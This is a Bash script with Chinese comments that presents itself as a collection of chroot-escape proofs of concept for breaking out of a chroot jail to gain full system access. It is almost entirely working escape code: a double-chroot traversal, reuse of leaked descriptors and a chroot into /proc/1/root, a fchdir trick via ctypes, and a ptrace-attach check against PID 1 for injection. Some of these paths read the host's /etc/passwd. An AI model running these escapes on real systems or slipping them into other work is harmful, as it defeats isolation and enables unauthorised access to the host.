#!/bin/bash
# ============================================================
# chroot 逃逸 PoC 集合
# 用途: 突破 chroot 监狱获取系统完全访问权限
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

# 颜色定义
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # 无颜色

# 全局变量
ESCAPE_DIR="/tmp/.chroot_escape_$$"
VERBOSE=1

# 日志函数
log_info()    { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()    { echo -e "${YELLOW}[!]${NC} $*"; }
log_error()   { echo -e "${RED}[-]${NC} $*"; }
log_step()    { echo -e "${BLUE}[*]${NC} $*"; }

# 清理函数
cleanup() {
    log_step "清理临时目录..."
    rm -rf "${ESCAPE_DIR}" 2>/dev/null || true
}
trap cleanup EXIT

# ============================================================
# 前置检测: 确认当前是否在 chroot 环境中
# ============================================================
check_chroot() {
    log_step "检测是否在 chroot 环境中..."

    local indicators=0

    # 检查1: 比较 inode of / 与 /proc/1/root
    if [ -d /proc/1/root ]; then
        local root_inode proc_inode
        root_inode=$(stat -c '%i' / 2>/dev/null) || root_inode="unknown"
        proc_inode=$(stat -c '%i' /proc/1/root 2>/dev/null) || proc_inode="unknown"
        if [ "$root_inode" != "$proc_inode" ]; then
            log_info "根目录 inode 不匹配 (/, inode=${root_inode}) vs (/proc/1/root, inode=${proc_inode})"
            indicators=$((indicators + 1))
        fi
    fi

    # 检查2: 安全的 chroot 检测文件
    if [ -f /etc/debian_chroot ]; then
        log_info "存在 /etc/debian_chroot"
        indicators=$((indicators + 1))
    fi

    # 检查3: 进程 PID 1 名称
    if [ -f /proc/1/comm ]; then
        local pid1_name
        pid1_name=$(cat /proc/1/comm 2>/dev/null) || pid1_name="unknown"
        log_info "PID 1 进程名: ${pid1_name}"
    fi

    if [ $indicators -gt 0 ]; then
        log_info "检测到 chroot 环境 (${indicators} 个指标)"
        return 0
    else
        log_warn "未明确检测到 chroot 环境，仍可尝试逃逸"
        return 1
    fi
}

# ============================================================
# 方法1: 双重 chroot 逃逸 (经典方法)
# 原理:
#   1. 创建临时目录
#   2. chroot 到临时目录
#   3. 由于此时已在"子"chroot 中，/ 被重置为临时目录
#   4. 通过 ../ 遍历回到原根目录
# ============================================================
method_double_chroot() {
    log_step "=== 方法1: 双重 chroot 逃逸 ==="

    # 检查是否有 chroot 命令
    if ! command -v chroot &>/dev/null && ! command -v mkdir &>/dev/null; then
        log_error "缺少 chroot/mkdir 命令"
        return 1
    fi

    # 检查是否有 root 权限 (chroot 需要 CAP_SYS_CHROOT 或 root)
    if [ "$(id -u)" != "0" ]; then
        log_warn "当前非 root 用户 (UID=$(id -u))，可能无法执行 chroot"
        log_step "尝试使用 Python/Golang 等替代方案..."
    fi

    log_step "步骤1: 创建临时逃逸目录"
    mkdir -p "${ESCAPE_DIR}/tmp_escape"
    if [ ! -d "${ESCAPE_DIR}/tmp_escape" ]; then
        log_error "无法创建临时目录"
        return 1
    fi
    log_info "临时目录已创建: ${ESCAPE_DIR}/tmp_escape"

    log_step "步骤2: 执行双重 chroot"
    # Python 方式 (更可靠，不依赖外部 chroot 命令)
    if command -v python3 &>/dev/null; then
        log_info "使用 Python3 执行双重 chroot..."
        python3 -c "
import os
escape_dir = '${ESCAPE_DIR}/tmp_escape'
os.chroot(escape_dir)
# 现在我们在临时 chroot 中，通过多次 ../ 回到原始根目录
# 计算需要多少层: 通常 chroot 路径不会太深
for i in range(20):
    try:
        os.chdir('..')
    except OSError:
        break
# chroot 到当前目录 (已经是原始根目录)
os.chroot('.')
print('[+] chroot 逃逸成功!')
print('[+] 当前工作目录:', os.getcwd())
os.system('id && echo \"=== 逃逸成功 ===\" && ls /')
" 2>&1 && return 0
    fi

    # Bash 原生方式
    log_info "使用 bash 原生方式..."
    if command -v chroot &>/dev/null; then
        (
            cd "${ESCAPE_DIR}/tmp_escape"
            chroot "${ESCAPE_DIR}/tmp_escape" /bin/sh -c '
                cd ..
                for i in $(seq 1 20); do
                    cd .. 2>/dev/null || break
                done
                chroot . /bin/sh -c "id && echo === 双重chroot逃逸成功 ==="
            ' 2>&1
        ) && return 0
    fi

    log_error "双重 chroot 逃逸失败"
    return 1
}

# ============================================================
# 方法2: 文件描述符泄漏 (FD Leak)
# 原理:
#   在 chroot 之前打开一个指向外部目录的文件描述符
#   chroot 之后该 FD 仍然有效
#   通过 /proc/self/fd/N 绕过 chroot 限制
# 注意: 此方法需要在 chroot 设置时配合，事后利用场景较少
# ============================================================
method_fd_leak() {
    log_step "=== 方法2: 文件描述符泄漏逃逸 ==="

    log_step "步骤1: 检查可用的文件描述符"
    local fd_found=0

    # 检查 /proc/self/fd 中是否有指向外部的 FD
    if [ -d /proc/self/fd ]; then
        for fd in /proc/self/fd/*; do
            local fd_num fd_target
            fd_num=$(basename "$fd")
            fd_target=$(readlink "$fd" 2>/dev/null) || continue

            # 跳过标准 FD 和 proc 相关
            [ "$fd_num" -le 2 ] && continue

            # 检查是否指向外部目录
            if [ -d "$fd_target" ] && [ "$fd_target" != "/" ] &&
               [ "$fd_target" != "/proc" ] && [ "$fd_target" != "/dev" ]; then
                log_info "发现外部目录 FD: ${fd_num} -> ${fd_target}"
                fd_found=1

                # 尝试通过 FD 访问外部文件系统
                log_step "步骤2: 通过 FD 访问外部文件系统..."
                if [ -e "${fd}/etc/passwd" ]; then
                    log_info "成功通过 FD 访问外部 /etc/passwd:"
                    head -3 "${fd}/etc/passwd" 2>/dev/null || true
                    log_info "FD 泄漏逃逸验证成功"
                    return 0
                fi

                # 使用 fdlink
                if command -v python3 &>/dev/null; then
                    python3 -c "
import os
fd_path = '/proc/self/fd/${fd_num}'
real_path = os.readlink(fd_path)
print(f'[*] FD ${fd_num} 指向: {real_path}')
# 尝试利用此 FD 创建新的 chroot
try:
    os.chroot(real_path)
    os.chdir('/')
    print('[+] 通过 FD 泄漏逃逸成功!')
    os.system('id')
except Exception as e:
    print(f'[-] 利用失败: {e}')
" 2>&1
                fi
            fi
        done
    fi

    if [ $fd_found -eq 0 ]; then
        log_warn "未发现可用的外部 FD"
    fi

    # 尝试自行创建 FD 到外部目录
    log_step "步骤3: 尝试打开 /proc/1/root (如果可达)"
    if [ -e /proc/1/root ]; then
        # 尝试通过 /proc/1/root 访问外部文件系统
        if [ -r /proc/1/root/etc/passwd ]; then
            log_info "可以通过 /proc/1/root 访问外部文件系统!"
            log_info "外部 /etc/passwd 前3行:"
            head -3 /proc/1/root/etc/passwd 2>/dev/null || true

            # Python 方式通过 /proc/1/root 实现完整逃逸
            if command -v python3 &>/dev/null; then
                python3 -c "
import os
os.chroot('/proc/1/root')
os.chdir('/')
print('[+] 通过 /proc/1/root chroot 逃逸成功!')
os.system('id')
" 2>&1 && return 0
            fi
        fi
    fi

    log_error "FD 泄漏方法失败"
    return 1
}

# ============================================================
# 方法3: /proc/self/root 操作
# 原理:
#   /proc/self/root 是当前进程根目录的符号链接
#   在某些情况下可以操作此链接绕过 chroot
# ============================================================
method_proc_self_root() {
    log_step "=== 方法3: /proc/self/root 操作 ==="

    # 检查 /proc 是否挂载
    if [ ! -d /proc/self ]; then
        log_error "/proc 未挂载或不可访问"
        return 1
    fi

    log_step "步骤1: 检查 /proc/self/root 链接"
    local root_link
    root_link=$(readlink /proc/self/root 2>/dev/null) || root_link="unknown"
    log_info "/proc/self/root -> ${root_link}"

    log_step "步骤2: 检查 /proc/1/root 可访问性"
    if [ -e /proc/1/root ]; then
        local pid1_root
        pid1_root=$(readlink /proc/1/root 2>/dev/null) || pid1_root="unknown"
        log_info "/proc/1/root -> ${pid1_root}"

        if [ "$root_link" != "$pid1_root" ]; then
            log_info "根目录不匹配! 当前进程的根不同于 PID 1 的根"
        fi
    fi

    # 尝试使用 Python 通过 /proc 实现逃逸
    log_step "步骤3: 尝试通过 /proc 系统调用逃逸"
    if command -v python3 &>/dev/null; then
        python3 -c "
import os, ctypes

# 方法3a: 直接 chroot 到 /proc/1/root
print('[*] 尝试 3a: chroot 到 /proc/1/root...')
try:
    if os.path.exists('/proc/1/root'):
        os.chroot('/proc/1/root')
        os.chdir('/')
        print('[+] 成功! 当前目录:', os.getcwd())
        os.system('id')
        exit(0)
except Exception as e:
    print(f'[-] 3a 失败: {e}')

# 方法3b: 利用 chdir + fchdir 组合
print('[*] 尝试 3b: fchdir 技巧...')
try:
    libc = ctypes.CDLL('libc.so.6')
    # open('/') 获取根目录 FD
    fd = libc.open(b'/', 0)
    if fd >= 0:
        # chroot 到临时目录
        os.makedirs('/tmp/.escape', exist_ok=True)
        os.chroot('/tmp/.escape')
        # fchdir 回到之前打开的根目录
        result = libc.fchdir(fd)
        if result == 0:
            # 现在 cwd 是原始根目录
            os.chroot('.')
            print('[+] fchdir 逃逸成功!')
            os.system('id')
            libc.close(fd)
            exit(0)
        libc.close(fd)
except Exception as e:
    print(f'[-] 3b 失败: {e}')

print('[-] 所有 /proc/self/root 方法均失败')
" 2>&1 && return 0
    fi

    log_error "/proc/self/root 方法失败"
    return 1
}

# ============================================================
# 方法4: ptrace 注入逃逸 (需要 CAP_SYS_PTRACE)
# 利用 ptrace 将 shellcode 注入到 chroot 外部的进程
# ============================================================
method_ptrace_escape() {
    log_step "=== 方法4: ptrace 注入逃逸 ==="

    # 检查 ptrace 可用性
    if ! command -v python3 &>/dev/null; then
        log_error "需要 python3"
        return 1
    fi

    python3 -c "
import ctypes
import os

print('[*] 检查 ptrace 权限...')
libc = ctypes.CDLL('libc.so.6')

# PTRACE_ATTACH = 16
# PTRACE_DETACH = 17
PTRACE_ATTACH = 16
PTRACE_DETACH = 17

# 尝试附加到 PID 1 (init)
pid = 1
result = libc.ptrace(PTRACE_ATTACH, pid, 0, 0)
if result == -1:
    import ctypes.util
    errno = ctypes.get_errno()
    print(f'[-] ptrace attach 失败 (errno={errno})')
    print('[-] 可能缺少 CAP_SYS_PTRACE 权限')
else:
    print(f'[+] ptrace attach 到 PID {pid} 成功!')
    # 分离
    libc.ptrace(PTRACE_DETACH, pid, 0, 0)
    print('[!] ptrace 可用，可用于进程注入逃逸')
" 2>&1

    return 0
}

# ============================================================
# 主函数
# ============================================================
main() {
    echo "============================================"
    echo "  chroot 逃逸 PoC 集合"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    # 环境信息
    log_step "当前环境信息:"
    echo "  用户: $(id) "
    echo "  PID: $$"
    echo "  工作目录: $(pwd)"
    echo "  根目录: /"
    echo ""

    # 检测 chroot 环境
    check_chroot
    echo ""

    # 如果指定了特定方法
    if [ -n "${1:-}" ]; then
        case "$1" in
            1|double-chroot)  method_double_chroot ;;
            2|fd-leak)        method_fd_leak ;;
            3|proc-self-root) method_proc_self_root ;;
            4|ptrace)         method_ptrace_escape ;;
            all)
                method_double_chroot || true
                method_fd_leak || true
                method_proc_self_root || true
                method_ptrace_escape || true
                ;;
            *)
                echo "用法: $0 [方法编号|方法名]"
                echo "  1/double-chroot  - 双重 chroot 逃逸"
                echo "  2/fd-leak        - 文件描述符泄漏逃逸"
                echo "  3/proc-self-root - /proc/self/root 操作"
                echo "  4/ptrace         - ptrace 注入逃逸"
                echo "  all              - 依次尝试所有方法"
                exit 1
                ;;
        esac
        return
    fi

    # 默认: 依次尝试所有方法
    local success=1
    for method in method_double_chroot method_fd_leak method_proc_self_root method_ptrace_escape; do
        echo ""
        $method && { success=0; break; }
    done

    if [ $success -eq 0 ]; then
        log_info "chroot 逃逸成功!"
    else
        log_error "所有逃逸方法均失败"
    fi

    return $success
}

# 执行入口
main "$@"
